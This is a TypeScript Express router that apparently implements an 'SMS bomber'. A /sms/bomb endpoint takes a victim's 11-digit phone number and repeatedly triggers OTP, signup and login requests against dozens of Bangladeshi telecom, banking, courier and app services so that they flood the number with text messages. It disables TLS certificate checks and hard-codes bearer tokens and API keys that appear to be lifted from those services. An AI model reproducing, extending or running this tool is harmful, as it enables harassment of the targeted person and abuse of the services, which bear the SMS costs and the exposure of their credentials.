import { Router, type IRouter } from "express";
import https from "https";
import http from "http";

const router: IRouter = Router();

const agent = new https.Agent({ rejectUnauthorized: false });

async function makeRequest(url: string, options: RequestInit & { body?: string }): Promise<boolean> {
  return new Promise((resolve) => {
    try {
      const urlObj = new URL(url);
      const isHttps = urlObj.protocol === "https:";
      const lib = isHttps ? https : http;
      const requestOptions: https.RequestOptions = {
        hostname: urlObj.hostname,
        port: urlObj.port || (isHttps ? 443 : 80),
        path: urlObj.pathname + urlObj.search,
        method: options.method || "GET",
        headers: (options.headers as Record<string, string>) || {},
        timeout: 8000,
        ...(isHttps ? { agent } : {}),
      };
      const req = lib.request(requestOptions, (res) => {
        res.resume();
        res.on("end", () => resolve(true));
      });
      req.on("error", () => resolve(false));
      req.on("timeout", () => { req.destroy(); resolve(false); });
      if (options.body) req.write(options.body);
      req.end();
    } catch {
      resolve(false);
    }
  });
}

function json(obj: unknown) {
  return JSON.stringify(obj);
}

const APIS: Array<{ name: string; fn: (number: string) => Promise<boolean> }> = [
  {
    name: "PaperFly",
    fn: (n) => makeRequest("https://go-app.paperfly.com.bd/merchant/api/react/registration/request_registration.php", {
      method: "POST",
      headers: { accept: "application/json", "content-type": "application/json" },
      body: json({ full_name: "Test User", company_name: "Test Co", email_address: "test@email.com", phone_number: n }),
    }),
  },
  {
    name: "Ghoori",
    fn: (n) => makeRequest("https://api.ghoorilearning.com/api/auth/signup/otp", {
      method: "POST",
      headers: { accept: "application/json", "content-type": "application/json" },
      body: json({ mobile_no: n }),
    }),
  },
  {
    name: "Doctime",
    fn: (n) => makeRequest("https://us-central1-doctime-465c7.cloudfunctions.net/sendAuthenticationOTPToPhoneNumber", {
      method: "POST",
      headers: { accept: "application/json", "content-type": "application/json" },
      body: json({ data: { country_calling_code: "88", contact_no: n } }),
    }),
  },
  {
    name: "Sundarban",
    fn: (n) => makeRequest("https://api-gateway.sundarbancourierltd.com/graphql", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ operationName: "CreateAccessToken", variables: { accessTokenFilter: { userName: n } }, query: "mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) { createAccessToken(accessTokenFilter: $accessTokenFilter) { message statusCode result { phone otpCounter } } }" }),
    }),
  },
  {
    name: "Apex4U",
    fn: (n) => makeRequest("https://api.apex4u.com/api/auth/login", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phoneNumber: n }),
    }),
  },
  {
    name: "Robi",
    fn: (n) => makeRequest("https://webapi.robi.com.bd/v1/send-otp", {
      method: "POST",
      headers: { Authorization: "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTY5MjY0MjcyOCwibmJmIjoxNjkyNjQyNzI4LCJleHAiOjE2OTI2NDYzMjgsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.5xbPa1JiodXeIST6v9c0f_4thF6tTBzaLLfuHlN7NSc", "Content-Type": "application/json" },
      body: json({ phone_number: n, type: "doorstep" }),
    }),
  },
  {
    name: "Banglalink",
    fn: (n) => makeRequest(`https://web-api.banglalink.net/api/v1/user/number/validation/${n}`, { method: "GET" }),
  },
  {
    name: "Banglalink OTP",
    fn: (n) => makeRequest("https://web-api.banglalink.net/api/v1/user/otp-login/request", {
      method: "POST",
      headers: { "client-security-token": "1737117495202678a4f37314e5=NDM4MDljM2MxNmQxMWNjNTcwM2JkODAwMjBhMjJkZjY5NDgxODkxMzk3N2MxYWRjZWRjMTc0YWQxODllMWUwZQ", "content-type": "application/json" },
      body: json({ mobile: n }),
    }),
  },
  {
    name: "Grameenphone",
    fn: (n) => makeRequest("https://webloginda.grameenphone.com/backend/api/v1/otp", {
      method: "POST",
      headers: { "content-type": "application/x-www-form-urlencoded" },
      body: `msisdn=${n}`,
    }),
  },
  {
    name: "Robi Offer",
    fn: (n) => makeRequest("https://webapi.robi.com.bd/v1/send-otp", {
      method: "POST",
      headers: { Authorization: "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTczNzExNzc2MSwibmJmIjoxNzM3MTE3NzYxLCJleHAiOjE3MzcxMjEzNjEsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.ZIMcWOnJi-7BcYkghuWGOuvK9oJZ9M-aS1G-wasT9OI", "content-type": "application/json" },
      body: json({ phone_number: n, type: "my_offer" }),
    }),
  },
  {
    name: "Robi DA",
    fn: (n) => makeRequest("https://da-api.robi.com.bd/da-nll/otp/send", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ msisdn: n }),
    }),
  },
  {
    name: "Robi Chat",
    fn: (n) => makeRequest("https://webapi.robi.com.bd/v1/chat/send-otp", {
      method: "POST",
      headers: { Authorization: "Bearer eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJqdGkiOiJnaGd4eGM5NzZoaiIsImlhdCI6MTczNzExNzc2MSwibmJmIjoxNzM3MTE3NzYxLCJleHAiOjE3MzcxMjEzNjEsInVpZCI6IjU3OGpmZkBoZ2hoaiIsInN1YiI6IlJvYmlXZWJTaXRlVjIifQ.ZIMcWOnJi-7BcYkghuWGOuvK9oJZ9M-aS1G-wasT9OI", "content-type": "application/json" },
      body: json({ phone_number: n, name: "Test User", type: "video-chat" }),
    }),
  },
  {
    name: "Redx",
    fn: (n) => makeRequest("https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phoneNumber: n }),
    }),
  },
  {
    name: "Fundesh",
    fn: (n) => makeRequest("https://fundesh.com.bd/api/auth/generateOTP", {
      method: "POST",
      headers: { "content-type": "application/json; charset=UTF-8" },
      body: json({ msisdn: n }),
    }),
  },
  {
    name: "Bikroy",
    fn: (n) => makeRequest(`https://bikroy.com/data/phone_number_login/verifications/phone_login?phone=${n}`, { method: "GET" }),
  },
  {
    name: "MotionView",
    fn: (n) => makeRequest("https://api.motionview.com.bd/api/send-otp-phone-signup", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: n }),
    }),
  },
  {
    name: "Chorki",
    fn: (n) => makeRequest("https://api-dynamic.chorki.com/v2/auth/login?country=BD&platform=web", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ number: "+88" + n }),
    }),
  },
  {
    name: "Jatri",
    fn: (n) => makeRequest("https://user-api.jslglobal.co:444/v2/send-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: "+88" + n, jatri_token: "J9vuqzxHyaWa3VaT66NsvmQdmUmwwrHj" }),
    }),
  },
  {
    name: "ChinaOnline",
    fn: (n) => makeRequest(`https://chinaonlinebd.com/api/login/getOtp?phone=${n}`, { method: "GET" }),
  },
  {
    name: "Deepto",
    fn: (n) => makeRequest("https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ number: "+88" + n }),
    }),
  },
  {
    name: "Shikho",
    fn: (n) => makeRequest("https://api.shikho.com/auth/v2/send/sms", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: n, type: "student", auth_type: "signup", vendor: "shikho" }),
    }),
  },
  {
    name: "Redx Signup",
    fn: (n) => makeRequest("https://api.redx.com.bd/v1/user/signup", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ name: "Test User", phoneNumber: n, service: "redx" }),
    }),
  },
  {
    name: "Bioscope",
    fn: (n) => makeRequest(`https://www.bioscopelive.com/en/login/send-otp?phone=88${n}&operator=bd-otp`, { method: "POST", headers: { "content-type": "application/json" }, body: "" }),
  },
  {
    name: "Binge",
    fn: (n) => makeRequest(`https://ss.binge.buzz/otp/send/login${n}`, { method: "POST", headers: { "content-type": "application/json" }, body: "" }),
  },
  {
    name: "AppLink",
    fn: (n) => makeRequest("https://applink.com.bd/appstore-v4-server/login/otp/request", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ msisdn: "88" + n }),
    }),
  },
  {
    name: "Chokrojan",
    fn: (n) => makeRequest("https://chokrojan.com/api/v1/passenger/login/mobile", {
      method: "POST",
      headers: { "content-type": "application/json", "domain-name": "chokrojan.com", "user-platform": "3" },
      body: json({ mobile_number: n }),
    }),
  },
  {
    name: "Dhaka Bank",
    fn: (n) => makeRequest("https://ezybank.dhakabank.com.bd/VerifIDExt2/api/CustOnBoarding/VerifyMobileNumber", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ mobileNo: n, product_id: "250", requestChannel: "MOB", trackingStatus: 5 }),
    }),
  },
  {
    name: "Easy",
    fn: (n) => makeRequest("https://core.easy.com.bd/api/v1/registration", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ name: "Test User", email: "test@email.com", mobile: n, password: "pass123", password_confirmation: "pass123", device_key: "test123" }),
    }),
  },
  {
    name: "Eshop",
    fn: (n) => makeRequest("https://eshop-api.banglalink.net/api/v1/customer/send-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ type: "phone", phone: n }),
    }),
  },
  {
    name: "FSIBL",
    fn: (n) => makeRequest("https://freedom.fsiblbd.com/verifidext/api/CustOnBoarding/VerifyMobileNumber", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ mobileNo: n, product_id: "122", requestChannel: "MOB", trackingStatus: 5 }),
    }),
  },
  {
    name: "MyGP",
    fn: (n) => makeRequest(`https://api.mygp.cinematic.mobi/api/v1/otp/88${n}/SBENT_3GB7D`, {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ accessinfo: { access_token: "K165S6V6q4C6G7H0y9C4f5W7t5YeC6", referenceCode: "20190827042622" } }),
    }),
  },
  {
    name: "GP Shop",
    fn: (n) => makeRequest("https://bkshopthc.grameenphone.com/api/v1/fwa/request-for-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: n, email: "", language: "en" }),
    }),
  },
  {
    name: "Hishabee",
    fn: (n) => makeRequest(`https://app.hishabee.business/api/V2/otp/send?mobile_number=${n}`, { method: "POST", headers: { "content-type": "application/json" }, body: "" }),
  },
  {
    name: "Iqra",
    fn: (n) => makeRequest(`http://apibeta.iqra-live.com/api/v1/sent-otp/${n}`, { method: "GET" }),
  },
  {
    name: "Robi Smart",
    fn: (n) => makeRequest("https://smart1216.robi.com.bd/robi_sivr/public/login/phone", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ cli: n.replace(/^0/, "") }),
    }),
  },
  {
    name: "MCB",
    fn: (n) => makeRequest("https://www.mcbaffiliate.com/Affiliate/RequestOTP", {
      method: "POST",
      headers: { "content-type": "application/x-www-form-urlencoded" },
      body: `PhoneNumber=${n}`,
    }),
  },
  {
    name: "Mithai",
    fn: (n) => makeRequest("https://mithaibd.com/api/login/", {
      method: "POST",
      headers: { Authorization: "Bearer bWlzNTdAcHJhbmdyb3VwLmNvbTpJWE94N1NVUFYwYUE0Rjg4Nmg4bno5V2I2STUzNTNBQQ==", "content-type": "application/json" },
      body: json({ phone: n, email: `test${n}@gmail.com`, password1: "Pass123@", password2: "Pass123@", company_id: "2", storefront_id: "5" }),
    }),
  },
  {
    name: "EnglishMoja",
    fn: (n) => makeRequest("https://api.englishmojabd.com/api/v1/auth/login", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: "+88" + n }),
    }),
  },
  {
    name: "MoveOn",
    fn: (n) => makeRequest("https://moveon.com.bd/api/v1/customer/auth/phone/request-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: n }),
    }),
  },
  {
    name: "OshudPotro",
    fn: (n) => makeRequest("https://api.osudpotro.com/api/v1/users/send_otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ mobile: "+88-" + n, deviceToken: "app", language: "bn", os: "android" }),
    }),
  },
  {
    name: "MyGP Login",
    fn: (n) => makeRequest(`https://mygp.grameenphone.com/mygpapi/v2/otp-login?msisdn=88${n}&lang=en`, { method: "GET" }),
  },
  {
    name: "Qcoom",
    fn: (n) => makeRequest("https://auth.qcoom.com/api/v1/otp/send", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ mobileNumber: "+88" + n }),
    }),
  },
  {
    name: "Circle",
    fn: (n) => makeRequest("https://reseller.circle.com.bd/api/v2/auth/signup", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ name: "+88" + n, email_or_phone: "+88" + n, password: "pass123", password_confirmation: "pass123", register_by: "phone" }),
    }),
  },
  {
    name: "Shomvob",
    fn: (n) => makeRequest("https://backend-api.shomvob.co/api/v2/otp/phone?is_retry=0", {
      method: "POST",
      headers: { Authorization: "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IlNob212b2JUZWNoQVBJVXNlciIsImlhdCI6MTY2MzMzMDkzMn0.4Wa_u0ZL_6I37dYpwVfiJUkjM97V3_INKVzGYlZds1s", "content-type": "application/json" },
      body: json({ phone: n }),
    }),
  },
  {
    name: "ToyBox",
    fn: (n) => makeRequest("https://api.toybox.com.bd/api/v1/user/register", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ Operation: "CreateSubscription", MobileNumber: "88" + n, ServiceKey: "toybox" }),
    }),
  },
  {
    name: "Win2Gain",
    fn: (n) => makeRequest("https://win2gain.com/api/auth/send-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: "+88" + n }),
    }),
  },
  {
    name: "Kepler",
    fn: (n) => makeRequest("https://api.kepler.com.bd/api/v1/auth/send-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: n }),
    }),
  },
  {
    name: "Roots Edu",
    fn: (n) => makeRequest("https://roots.edu.bd/api/v1/student/send-otp", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: json({ phone: n }),
    }),
  },
];

router.post("/sms/bomb", async (req, res) => {
  const { phone, amount } = req.body as { phone?: string; amount?: number };

  if (!phone || !/^\d{11}$/.test(phone)) {
    res.status(400).json({ error: "Invalid phone number. Must be 11 digits." });
    return;
  }

  const count = Math.min(Math.max(Number(amount) || 1, 1), 5);

  const results: { name: string; success: boolean }[] = [];

  for (let cycle = 0; cycle < count; cycle++) {
    const cycleResults = await Promise.all(
      APIS.map(async (api) => {
        const success = await api.fn(phone);
        return { name: api.name, success };
      })
    );
    results.push(...cycleResults);
  }

  const successful = results.filter((r) => r.success).length;
  const failed = results.filter((r) => !r.success).length;

  res.json({
    total: results.length,
    successful,
    failed,
    apis: results,
  });
});

export default router;
